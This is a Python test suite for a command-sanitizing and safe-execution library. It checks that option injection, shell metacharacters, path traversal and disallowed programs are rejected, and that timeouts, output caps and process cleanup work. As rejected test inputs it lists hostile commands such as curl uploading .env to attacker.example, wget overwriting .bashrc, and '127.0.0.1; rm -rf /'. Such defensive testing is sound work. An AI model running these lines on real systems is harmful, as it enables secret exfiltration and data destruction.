import ast
import errno
import json
import gc
import os
import re
import subprocess
import sys
import threading
import time
from pathlib import Path

import pytest

from vibeshield.core.exec.command_sanitizer import (
    DEFAULT_COMMAND_POLICIES,
    VibeShieldCommandInjectionError,
    VibeShieldCommandPolicyError,
    build_default_command_policies,
    sanitize_shell_input,
    validate_safe_command,
)
from vibeshield.core.exec import safe_exec as safe_exec_module
from vibeshield.core.exec.safe_exec import VibeShieldExecLimitError, VibeShieldExecStartError, safe_exec

PREFIX = "[VibeShield] Command Injection Protection: "
VECTORS = json.loads(
    (Path(__file__).resolve().parents[3] / "test-vectors" / "command-policy.json").read_text(encoding="utf-8")
)
POLICY_NAMES = {
    "allowedFlags": "allowed_flags",
    "maxArgs": "max_args",
    "minPositionals": "min_positionals",
    "defaultFlags": "default_flags",
    "maxPositionals": "max_positionals",
    "timeoutMs": "timeout_ms",
}


def to_native(value):
    """Vector files use camelCase field names; the {"pattern": "..."} form is accepted by the API as it is."""
    if isinstance(value, list):
        return [to_native(item) for item in value]
    if isinstance(value, dict):
        return {POLICY_NAMES.get(key, key): to_native(item) for key, item in value.items()}
    return value


def to_native_map(policy_map):
    # Komut adları (dış anahtarlar) çevrilmez; yalnızca politika alanları çevrilir.
    if not isinstance(policy_map, dict):
        return policy_map
    return {name: to_native(policy) for name, policy in policy_map.items()}


CUSTOM = to_native_map(VECTORS["customPolicies"])
# Varsayılan politika platforma göre kurulur; vektörler POSIX biçimini sabitler.
POSIX_DEFAULTS = build_default_command_policies(False)

# Gerçek bir süreç: testlerin çalıştığı Python yorumlayıcısı, mutlak yol anahtarıyla.
PYTHON = sys.executable
PYTHON_POLICY = {PYTHON: {"allowed_flags": [{"flag": "-c", "value": re.compile(r"[^\n]+")}], "max_args": 2}}


def is_gone(pid):
    """True once the process is gone (or only a zombie waiting for its new parent to reap it)."""
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return True
    try:
        with open(f"/proc/{pid}/stat", encoding="ascii", errors="replace") as handle:
            text = handle.read()
    except OSError:
        return False
    return text[text.rindex(")") + 2] == "Z"


def wait_until_gone(pid):
    deadline = time.monotonic() + 1.0
    while not is_gone(pid) and time.monotonic() < deadline:
        time.sleep(0.02)
    assert is_gone(pid), f"process {pid} is still running"


def settled_thread_count():
    """Number of live threads once it has stopped changing.

    A reader thread of an earlier test can still be exiting when a test starts, so a single reading is not
    a baseline. Waits (at most 2 s) until the count has been the same for 300 ms and returns it.
    """
    deadline = time.monotonic() + 2.0
    count = threading.active_count()
    stable_since = time.monotonic()
    while time.monotonic() < deadline and time.monotonic() - stable_since < 0.3:
        time.sleep(0.02)
        current = threading.active_count()
        if current != count:
            count = current
            stable_since = time.monotonic()
    return count


def open_fds():
    # Önceki testlerden kalan, henüz toplanmamış nesnelerin tanıtıcıları ölçümü bozmasın.
    gc.collect()
    return len(os.listdir("/proc/self/fd"))


def run_python(script, options=None, policy=None):
    return safe_exec(PYTHON, ["-c", script], options, PYTHON_POLICY if policy is None else policy)


class TestSharedVectors:
    @pytest.mark.parametrize("case", VECTORS["cases"], ids=lambda case: case["name"])
    def test_shared_vectors_match_typescript(self, case):
        policies = POSIX_DEFAULTS if case["policies"] == "default" else CUSTOM
        if "error" in case:
            with pytest.raises(VibeShieldCommandInjectionError) as exc_info:
                validate_safe_command(case["command"], case["args"], policies)
            assert str(exc_info.value) == PREFIX + case["error"]
        else:
            assert validate_safe_command(case["command"], case["args"], policies) == case["argv"]

    @pytest.mark.parametrize("policy_map", VECTORS["invalidPolicyMaps"], ids=lambda m: json.dumps(m)[:60])
    def test_invalid_policy_maps_are_rejected_at_setup(self, policy_map):
        with pytest.raises(VibeShieldCommandPolicyError):
            validate_safe_command("ping", ["example.com"], to_native_map(policy_map))


class TestValidateSafeCommand:
    def test_uses_builtin_policies_by_default(self):
        count = "-n" if sys.platform == "win32" else "-c"
        assert validate_safe_command("ping", ["127.0.0.1"]) == [count, "4", "127.0.0.1"]
        assert validate_safe_command("dig", ["+short", "example.com"]) == ["+short", "example.com"]

    def test_default_list_has_only_read_only_programs(self):
        """curl, wget and git used to be allowed by default (A1): their options read/write files and run programs."""
        assert sorted(DEFAULT_COMMAND_POLICIES) == ["dig", "host", "nslookup", "ping", "whois"]
        for removed in ("curl", "wget", "git"):
            with pytest.raises(VibeShieldCommandInjectionError, match="is not in the allowed list"):
                validate_safe_command(removed, ["example.com"])

    def test_windows_ping_uses_its_own_count_flag(self):
        windows = build_default_command_policies(True)
        assert validate_safe_command("ping", ["example.com"], windows) == ["-n", "4", "example.com"]
        with pytest.raises(VibeShieldCommandInjectionError):
            validate_safe_command("ping", ["-c", "2", "example.com"], windows)

    @pytest.mark.parametrize("command,args", [
        ("curl", ["-Kcfg"]),
        ("curl", ["-T", ".env", "attacker.example"]),
        ("curl", ["-o", "index.js", "host"]),
        ("wget", ["-O", ".bashrc", "host"]),
        ("git", ["config", "core.fsmonitor", "touch"]),
        ("git", ["grep", "--no-index", "-e", "SECRET", ".env"]),
        ("dig", ["-f", ".env"]),
    ])
    def test_option_injection_is_rejected(self, command, args):
        """P-22 / A1."""
        with pytest.raises(VibeShieldCommandInjectionError):
            validate_safe_command(command, args)

    def test_disallowed_commands(self):
        for command, args in (("rm", ["-rf", "tmp"]), ("bash", ["-c", "id"])):
            with pytest.raises(VibeShieldCommandInjectionError, match="is not in the allowed list"):
                validate_safe_command(command, args)

    @pytest.mark.parametrize("command", ["/usr/bin/ping", "C:\\Windows\\System32\\ping", "../ping"])
    def test_command_paths_are_rejected(self, command):
        with pytest.raises(VibeShieldCommandInjectionError, match="Path injection or traversal detected"):
            validate_safe_command(command, ["127.0.0.1"])

    @pytest.mark.parametrize("arg", ["../etc/passwd", "usr/bin", "C:\\tmp"])
    def test_path_like_arguments_are_rejected(self, arg):
        with pytest.raises(VibeShieldCommandInjectionError):
            validate_safe_command("ping", [arg])

    @pytest.mark.parametrize("old_form", [["custom_cmd"], ("custom_cmd",), {"custom_cmd"}])
    def test_old_list_form_is_rejected_with_an_explanation(self, old_form):
        with pytest.raises(VibeShieldCommandPolicyError, match="every command needs an argument policy"):
            validate_safe_command("custom_cmd", [], old_form)

    def test_custom_policy_map_replaces_the_defaults(self):
        custom = {"custom_cmd": {"argument": "hostname"}}
        assert validate_safe_command("custom_cmd", ["example.com"], custom) == ["example.com"]
        with pytest.raises(VibeShieldCommandInjectionError, match="is not in the allowed list"):
            validate_safe_command("ping", ["127.0.0.1"], custom)

    def test_trailing_newline_is_rejected_g19(self):
        """`$` matches before a trailing newline in Python; the argument used to pass."""
        with pytest.raises(VibeShieldCommandInjectionError):
            validate_safe_command("ping", ["example.com\n"])
        custom = {"tool": {"argument": re.compile(r"^[a-z]+$")}}
        assert validate_safe_command("tool", ["abc"], custom) == ["abc"]
        with pytest.raises(VibeShieldCommandInjectionError):
            validate_safe_command("tool", ["abc\n"], custom)

    def test_pattern_must_match_the_whole_value(self):
        custom = {"tool": {"argument": re.compile(r"a|ab", re.MULTILINE)}}
        assert validate_safe_command("tool", ["ab"], custom) == ["ab"]
        for value in ("abc", "xa"):
            with pytest.raises(VibeShieldCommandInjectionError):
                validate_safe_command("tool", [value], custom)

    def test_compiled_patterns_use_ascii_classes_like_javascript_l3(self):
        """The digit and word classes are Unicode-aware in Python by default: fullwidth digits and "é" passed only here."""
        custom = {
            "num": {"argument": re.compile(r"\d+")},
            "word": {"argument": re.compile(r"\w+", re.UNICODE)},
            "text": {"argument": {"pattern": "\\d+"}},
            "nocase": {"argument": re.compile(r"[a-z]+", re.IGNORECASE)},
        }
        assert validate_safe_command("num", ["42"], custom) == ["42"]
        assert validate_safe_command("word", ["abc_1"], custom) == ["abc_1"]
        assert validate_safe_command("nocase", ["AbC"], custom) == ["AbC"]
        for command, value in (("num", "４"), ("num", "٣"), ("word", "é"), ("text", "４"), ("nocase", "ſ")):
            with pytest.raises(VibeShieldCommandInjectionError):
                validate_safe_command(command, [value], custom)

    def test_default_policies_are_read_only_l2(self):
        ping = DEFAULT_COMMAND_POLICIES["ping"]
        with pytest.raises(TypeError):
            DEFAULT_COMMAND_POLICIES["sh"] = {}
        with pytest.raises(TypeError):
            ping["max_args"] = 64
        with pytest.raises(TypeError):
            ping["allowed_flags"][0]["value"]["pattern"] = ".*"
        assert isinstance(ping["allowed_flags"], tuple)

    def test_bytes_pattern_and_unknown_kind_are_setup_errors(self):
        for argument in (re.compile(rb"[a-z]+"), "path", 5, True):
            with pytest.raises(VibeShieldCommandPolicyError):
                validate_safe_command("tool", ["abc"], {"tool": {"argument": argument}})

    def test_boolean_limits_are_setup_errors(self):
        for policy in ({"max_args": True}, {"timeout_ms": True}, {"argument": "hostname", "min_positionals": True}):
            with pytest.raises(VibeShieldCommandPolicyError):
                validate_safe_command("tool", [], {"tool": policy})

    def test_errors_never_echo_the_submitted_value(self):
        secret = "hunter2-secret-token"
        attempts = [
            lambda: validate_safe_command(secret, []),
            lambda: validate_safe_command("/" + secret, []),
            lambda: validate_safe_command("ping", [secret + ";"]),
            lambda: validate_safe_command("ping", ["-" + secret]),
            lambda: validate_safe_command("ping", ["-c", secret, "example.com"]),
            lambda: sanitize_shell_input(secret + " x"),
        ]
        for attempt in attempts:
            with pytest.raises(VibeShieldCommandInjectionError) as exc_info:
                attempt()
            assert secret not in str(exc_info.value)

    def test_hostile_megabyte_input_is_linear(self):
        custom = {"tool": {"argument": "url"}, "name": {"argument": "hostname-or-ip"}}
        inputs = ["a." * 500_000, ":" * 1_000_000, "1." * 500_000, "https://" + "a-" * 500_000, "-" * 1_000_000]
        started = time.monotonic()
        for value in inputs:
            for run in (
                lambda: validate_safe_command("tool", [value], custom),
                lambda: validate_safe_command("name", [value], custom),
                lambda: sanitize_shell_input(value),
            ):
                with pytest.raises(VibeShieldCommandInjectionError):
                    run()
        assert time.monotonic() - started < 1.0


class TestSanitizeShellInput:
    def test_accepts_plain_tokens(self):
        for token in ("valid-input_123.test@domain:80", "google.com", "john_doe", "@org-pkg", "key:value"):
            assert sanitize_shell_input(token) == token

    def test_null_byte(self):
        with pytest.raises(VibeShieldCommandInjectionError, match="Null byte injection detected."):
            sanitize_shell_input("input\x00arg")

    @pytest.mark.parametrize("value", [
        "input arg", "arg;command", "arg|command", "arg&command", "arg\ncommand", "arg\rcommand",
        "`command`", "$VAR", "$(command)", "file.txt>out.txt", "file.txt<in.txt", "*.txt", "",
    ])
    def test_forbidden_characters(self, value):
        with pytest.raises(VibeShieldCommandInjectionError, match="contains forbidden characters"):
            sanitize_shell_input(value)

    def test_trailing_newline_g19(self):
        with pytest.raises(VibeShieldCommandInjectionError):
            sanitize_shell_input("example.com\n")

    @pytest.mark.parametrize("value", ["-v", "--help", "-Kcfg", "-"])
    def test_option_like_values_are_rejected(self, value):
        with pytest.raises(VibeShieldCommandInjectionError):
            sanitize_shell_input(value)

    @pytest.mark.parametrize("value", [1, None, ["a"], b"abc"])
    def test_non_strings_raise_the_typed_error(self, value):
        with pytest.raises(VibeShieldCommandInjectionError):
            sanitize_shell_input(value)


class TestSafeExecRealProcesses:
    def test_runs_and_captures_output_and_exit_code(self):
        result = run_python('import sys;sys.stdout.write("out");sys.stderr.write("err");sys.exit(3)')
        assert result == {"stdout": "out", "stderr": "err", "code": 3}

    def test_endless_output_is_cut_off_a6(self):
        started = time.monotonic()
        with pytest.raises(VibeShieldExecLimitError) as exc_info:
            run_python('import sys;exec("while True: sys.stdout.write(chr(121)*65536)")')
        assert exc_info.value.limit == "output"
        assert str(exc_info.value) == "[VibeShield] Command Execution: Command output exceeded 1048576 bytes."
        assert time.monotonic() - started < 8

    @pytest.mark.skipif(sys.platform == "win32", reason="yes is a POSIX program")
    def test_yes_with_a_custom_policy_raises_a6(self):
        with pytest.raises(VibeShieldExecLimitError) as exc_info:
            safe_exec("yes", [], None, {"yes": {}})
        assert exc_info.value.limit == "output"

    def test_stderr_counts_towards_the_same_cap(self):
        script = 'import sys;sys.stdout.write("a"*{n});sys.stdout.flush();sys.stderr.write("b"*{n})'
        with pytest.raises(VibeShieldExecLimitError):
            run_python(script.format(n=600), {"max_output_bytes": 1000})
        result = run_python(script.format(n=500), {"max_output_bytes": 1000})
        assert len(result["stdout"]) + len(result["stderr"]) == 1000

    def test_never_ending_program_is_killed_at_the_timeout_a6(self):
        started = time.monotonic()
        with pytest.raises(VibeShieldExecLimitError) as exc_info:
            run_python("import time;time.sleep(60)", {"timeout_ms": 300})
        assert exc_info.value.limit == "timeout"
        assert str(exc_info.value) == "[VibeShield] Command Execution: Command timed out after 300 ms."
        assert time.monotonic() - started < 5

    def test_policy_timeout_is_used_when_the_caller_gives_none(self):
        policy = {PYTHON: dict(PYTHON_POLICY[PYTHON], timeout_ms=250)}
        with pytest.raises(VibeShieldExecLimitError, match="250 ms"):
            run_python("import time;time.sleep(60)", None, policy)

    @pytest.mark.skipif(sys.platform == "win32", reason="uses a POSIX background child")
    def test_descendant_holding_the_pipe_does_not_hang_the_caller(self):
        script = 'import subprocess,sys;subprocess.Popen([sys.executable,"-c","import time;time.sleep(5)"])'
        started = time.monotonic()
        with pytest.raises(VibeShieldExecLimitError):
            run_python(script, {"timeout_ms": 500})
        assert time.monotonic() - started < 4

    def test_program_gets_no_stdin(self):
        result = run_python('import sys;sys.stdout.write("eof" if sys.stdin.read()=="" else "data")', {"timeout_ms": 5000})
        assert result["stdout"] == "eof"

    def test_minimal_environment_by_default(self, monkeypatch):
        monkeypatch.setenv("VIBESHIELD_TEST_SECRET", "hunter2")
        script = 'import os,json,sys;sys.stdout.write(json.dumps(sorted(os.environ)))'
        keys = json.loads(run_python(script)["stdout"])
        assert "VIBESHIELD_TEST_SECRET" not in keys
        assert "HOME" not in keys
        assert "PATH" in [key.upper() for key in keys]
        custom_env = {"ONLY": "this"}
        if sys.platform == "win32":
            custom_env["SYSTEMROOT"] = os.environ["SYSTEMROOT"]
        custom = json.loads(run_python(script, {"env": custom_env})["stdout"])
        assert "ONLY" in custom and "VIBESHIELD_TEST_SECRET" not in custom

    def test_no_shell_metacharacters_are_plain_text(self):
        result = run_python('import sys;sys.stdout.write("a;b|c$(id)`id`")')
        assert result["stdout"] == "a;b|c$(id)`id`"

    @pytest.mark.parametrize("options", [
        {"shell": True}, {"shell": False}, {"stdout": -1}, {"stderr": -1}, {"capture_output": True},
        {"text": True}, {"timeout": 5}, {"stdin": None},
    ])
    def test_conflicting_options_are_rejected_with_a_clear_error_p47(self, options):
        """`options={"stdout": PIPE}` used to surface as a ValueError from subprocess."""
        with pytest.raises(VibeShieldCommandPolicyError) as exc_info:
            run_python("pass", options)
        message = str(exc_info.value)
        assert "never runs a shell" in message if "shell" in options else "Output is always captured" in message

    @pytest.mark.parametrize("options", [
        {"timeout_ms": 0}, {"timeout_ms": -1}, {"timeout_ms": 1.5}, {"timeout_ms": "100"}, {"timeout_ms": True},
        {"timeout_ms": 300_001}, {"timeout_ms": float("inf")}, {"max_output_bytes": 0},
        {"max_output_bytes": 2 ** 40}, {"cwd": ""}, {"cwd": 5}, {"env": "PATH=/bin"}, {"env": {"A": 1}},
        {"env": {"A=B": "c"}}, "x", ["timeout_ms"],
    ])
    def test_invalid_limits_and_environments_are_setup_errors(self, options):
        with pytest.raises(VibeShieldCommandPolicyError):
            run_python("pass", options)

    def test_old_list_form_is_rejected(self):
        with pytest.raises(VibeShieldCommandPolicyError):
            safe_exec("yes", [], None, ["yes"])

    def test_command_is_not_stripped_a27_p47(self):
        """`" git "` used to pass validation and then fail with FileNotFoundError."""
        with pytest.raises(VibeShieldCommandInjectionError):
            safe_exec(f" {PYTHON} ", ["-c", "pass"], None, PYTHON_POLICY)
        with pytest.raises(VibeShieldCommandInjectionError):
            safe_exec(" ping ", ["127.0.0.1"])

    @pytest.mark.parametrize("args", [[1], [["-c", "pass"]], [None], [b"-c"], "x", None, 5, {"a": 1}])
    def test_non_string_arguments_raise_the_typed_error(self, args):
        with pytest.raises(VibeShieldCommandInjectionError):
            safe_exec(PYTHON, args, None, PYTHON_POLICY)

    def test_non_string_command_raises_the_typed_error(self):
        for command in (5, None, ["ping"], b"ping"):
            with pytest.raises(VibeShieldCommandInjectionError):
                safe_exec(command, [])

    def test_rejected_before_spawning(self):
        for command, args in (
            ("rm", ["-rf", "tmp"]),
            ("ping", ["127.0.0.1; rm -rf /"]),
            ("ping", ["-f", "127.0.0.1"]),
            ("curl", ["-Kcfg"]),
        ):
            with pytest.raises(VibeShieldCommandInjectionError):
                safe_exec(command, args)

    def test_missing_program_is_a_typed_start_error_l4(self):
        with pytest.raises(VibeShieldExecStartError) as exc_info:
            safe_exec("vibeshield-no-such-program", [], None, {"vibeshield-no-such-program": {}})
        error = exc_info.value
        assert error.code == "not-found"
        assert str(error) == "[VibeShield] Command Execution: The program could not be started (not-found)."
        # FileNotFoundError taşıdığı dosya adıyla birlikte erişilebilir kalmamalı.
        assert error.__cause__ is None and error.__context__ is None

    @pytest.mark.skipif(sys.platform == "win32", reason="POSIX permissions")
    def test_non_executable_file_is_permission_denied_l4(self, tmp_path):
        tool = tmp_path / "tool"
        tool.write_text("#!/bin/sh\necho hi\n")
        tool.chmod(0o644)
        with pytest.raises(VibeShieldExecStartError) as exc_info:
            safe_exec(str(tool), [], None, {str(tool): {}})
        assert exc_info.value.code == "permission-denied"
        assert str(tool) not in str(exc_info.value)

    @pytest.mark.parametrize("error,code", [
        (FileNotFoundError(errno.ENOENT, "No such file", "secret-path"), "not-found"),
        (NotADirectoryError(errno.ENOTDIR, "Not a directory", "secret-path"), "not-found"),
        (PermissionError(errno.EACCES, "Permission denied", "secret-path"), "permission-denied"),
        (OSError(errno.EPERM, "Operation not permitted"), "permission-denied"),
        (OSError(errno.EMFILE, "Too many open files"), "resource-exhausted"),
        (OSError(errno.ENFILE, "Too many open files in system"), "resource-exhausted"),
        (BlockingIOError(errno.EAGAIN, "Resource temporarily unavailable"), "resource-exhausted"),
        (MemoryError(), "resource-exhausted"),
        (OSError(errno.ENOMEM, "Cannot allocate memory"), "resource-exhausted"),
        (OSError(errno.EIO, "I/O error"), "spawn-failed"),
        (ValueError("embedded null byte"), "spawn-failed"),
        (subprocess.SubprocessError("Exception occurred in preexec_fn."), "spawn-failed"),
    ], ids=lambda value: value if isinstance(value, str) else type(value).__name__)
    def test_every_start_failure_maps_to_a_short_code_l4(self, monkeypatch, error, code):
        def failing_popen(*args, **kwargs):
            raise error

        monkeypatch.setattr(safe_exec_module.subprocess, "Popen", failing_popen)
        with pytest.raises(VibeShieldExecStartError) as exc_info:
            run_python("pass")
        assert exc_info.value.code == code
        assert "secret-path" not in str(exc_info.value)
        assert exc_info.value.__context__ is None

    @pytest.mark.skipif(sys.platform == "win32", reason="POSIX resource limits")
    def test_fd_exhaustion_never_leaks_an_untyped_error_h1(self):
        """200 concurrent calls under a low descriptor limit: every call ends with a result or a typed error."""
        script = "\n".join([
            "import collections, resource, sys, threading",
            "from vibeshield.core.exec.safe_exec import safe_exec, VibeShieldExecStartError",
            "resource.setrlimit(resource.RLIMIT_NOFILE, (60, 60))",
            "policy = {sys.executable: {'allowed_flags': [{'flag': '-c', 'value': {'pattern': '.+'}}], 'max_args': 2}}",
            "seen = collections.Counter()",
            "def work():",
            "    try:",
            "        safe_exec(sys.executable, ['-c', 'import time;time.sleep(0.3)'], {'timeout_ms': 20000}, policy)",
            "        seen['ok'] += 1",
            "    except VibeShieldExecStartError as error:",
            "        seen['start:' + error.code] += 1",
            "    except BaseException as error:",
            "        seen['untyped:' + type(error).__name__] += 1",
            "threads = [threading.Thread(target=work) for _ in range(200)]",
            "[t.start() for t in threads]",
            "[t.join() for t in threads]",
            "print(dict(seen))",
        ])
        env = dict(os.environ, PYTHONPATH=str(Path(__file__).resolve().parents[1] / "src"))
        done = subprocess.run([sys.executable, "-B", "-c", script], capture_output=True, text=True, env=env, timeout=120)
        assert done.returncode == 0, done.stderr
        seen = ast.literal_eval(done.stdout.strip().splitlines()[-1])
        assert sum(seen.values()) == 200
        assert not [key for key in seen if key.startswith("untyped")], seen
        assert seen.get("start:resource-exhausted", 0) > 0, seen

    @pytest.mark.skipif(sys.platform == "win32", reason="POSIX process groups")
    @pytest.mark.parametrize("limit", ["timeout", "output"])
    def test_descendants_are_killed_and_nothing_is_leaked_m2(self, tmp_path, limit):
        """Only the direct child used to be killed: descendants lived on, with 2 threads and 2 pipes per call."""
        flood = 'exec("while True: sys.stdout.write(chr(121)*65536)")' if limit == "output" else "time.sleep(60)"
        threads_before, fds_before = settled_thread_count(), open_fds()
        pids = []
        for i in range(5):
            pid_file = tmp_path / f"{limit}-{i}.pid"
            script = (
                "import subprocess,sys,time;"
                'c=subprocess.Popen([sys.executable,"-c","import time;time.sleep(60)"]);'
                f'open({str(pid_file)!r},"w").write(str(c.pid));{flood}'
            )
            started = time.monotonic()
            with pytest.raises(VibeShieldExecLimitError) as exc_info:
                run_python(script, {"timeout_ms": 600 if limit == "timeout" else 10000})
            assert exc_info.value.limit == limit
            assert time.monotonic() - started < (1.2 if limit == "timeout" else 5)
            pids.append(int(pid_file.read_text()))
        for pid in pids:
            wait_until_gone(pid)
        # Sızıntı yok = sayı aynı. İki ölçüm de sayı durulduktan sonra alınır; `<=` çıkan bir iş parçacığıyla
        # dengelenen bir sızıntıyı gizlerdi.
        assert settled_thread_count() == threads_before
        assert open_fds() <= fds_before

    @pytest.mark.skipif(sys.platform == "win32", reason="POSIX process groups")
    def test_child_runs_in_its_own_process_group_m2(self):
        result = run_python("import os,sys;sys.stdout.write(str(os.getpgid(0)==os.getpid())+' '+str(os.getpgid(0)))")
        own_group, group = result["stdout"].split()
        assert own_group == "True" and int(group) != os.getpgid(0)

    @pytest.mark.skipif(sys.platform == "win32", reason="POSIX process groups")
    def test_timeout_is_honoured_when_the_kill_fails_m1(self, monkeypatch):
        """A child that cannot be killed (setuid, sudo) used to block the caller for its whole lifetime."""
        created = []
        real_popen = subprocess.Popen

        class UnkillablePopen(real_popen):
            def __init__(self, *args, **kwargs):
                super().__init__(*args, **kwargs)
                created.append(self)

            def kill(self):
                raise PermissionError(errno.EPERM, "Operation not permitted")

        def denied(*args):
            raise PermissionError(errno.EPERM, "Operation not permitted")

        monkeypatch.setattr(safe_exec_module.subprocess, "Popen", UnkillablePopen)
        monkeypatch.setattr(safe_exec_module.os, "killpg", denied, raising=False)
        started = time.monotonic()
        try:
            with pytest.raises(VibeShieldExecLimitError) as exc_info:
                run_python("import time;time.sleep(8)", {"timeout_ms": 300})
            assert exc_info.value.limit == "timeout"
            assert time.monotonic() - started < 2.0
        finally:
            monkeypatch.undo()
            for process in created:
                real_popen.kill(process)
                process.wait(timeout=5)

    @pytest.mark.skipif(sys.platform == "win32", reason="POSIX process groups")
    @pytest.mark.parametrize("failing_start", [1, 2])
    def test_child_is_killed_and_reaped_when_a_reader_cannot_start_l1(self, monkeypatch, failing_start):
        created = []
        real_popen = subprocess.Popen

        class RecordingPopen(real_popen):
            def __init__(self, *args, **kwargs):
                super().__init__(*args, **kwargs)
                created.append(self)

        real_start = threading.Thread.start
        calls = {"count": 0}

        def flaky_start(self):
            calls["count"] += 1
            if calls["count"] == failing_start:
                raise RuntimeError("can't start new thread")
            return real_start(self)

        threads_before, fds_before = settled_thread_count(), open_fds()
        monkeypatch.setattr(safe_exec_module.subprocess, "Popen", RecordingPopen)
        monkeypatch.setattr(threading.Thread, "start", flaky_start)
        started = time.monotonic()
        with pytest.raises(VibeShieldExecStartError) as exc_info:
            run_python("import time;time.sleep(47)", {"timeout_ms": 5000})
        monkeypatch.undo()
        assert exc_info.value.code == "resource-exhausted"
        assert time.monotonic() - started < 2.0
        assert len(created) == 1 and created[0].returncode is not None
        # Sızıntı yok = sayı aynı. İki ölçüm de sayı durulduktan sonra alınır; `<=` çıkan bir iş parçacığıyla
        # dengelenen bir sızıntıyı gizlerdi.
        assert settled_thread_count() == threads_before
        assert open_fds() <= fds_before

    def test_none_means_the_default_everywhere_l5(self):
        policy = {PYTHON: dict(PYTHON_POLICY[PYTHON], timeout_ms=None, min_positionals=None, default_flags=None)}
        options = {"timeout_ms": None, "max_output_bytes": None, "cwd": None, "env": None}
        assert run_python('import sys;sys.stdout.write("ok")', options, policy)["stdout"] == "ok"
        assert validate_safe_command("dig", ["+short", "example.com"], None) == ["+short", "example.com"]

    def test_output_is_decoded_as_utf8(self):
        result = run_python("import sys;sys.stdout.buffer.write(bytes([0xc3,0xa9,0xff]))")
        assert result["stdout"] == "é\ufffd"

    @pytest.mark.skipif(sys.platform == "win32", reason="POSIX signals")
    def test_code_is_none_when_ended_by_a_signal(self):
        result = run_python("import os,signal;os.kill(os.getpid(),signal.SIGTERM)")
        assert result["code"] is None
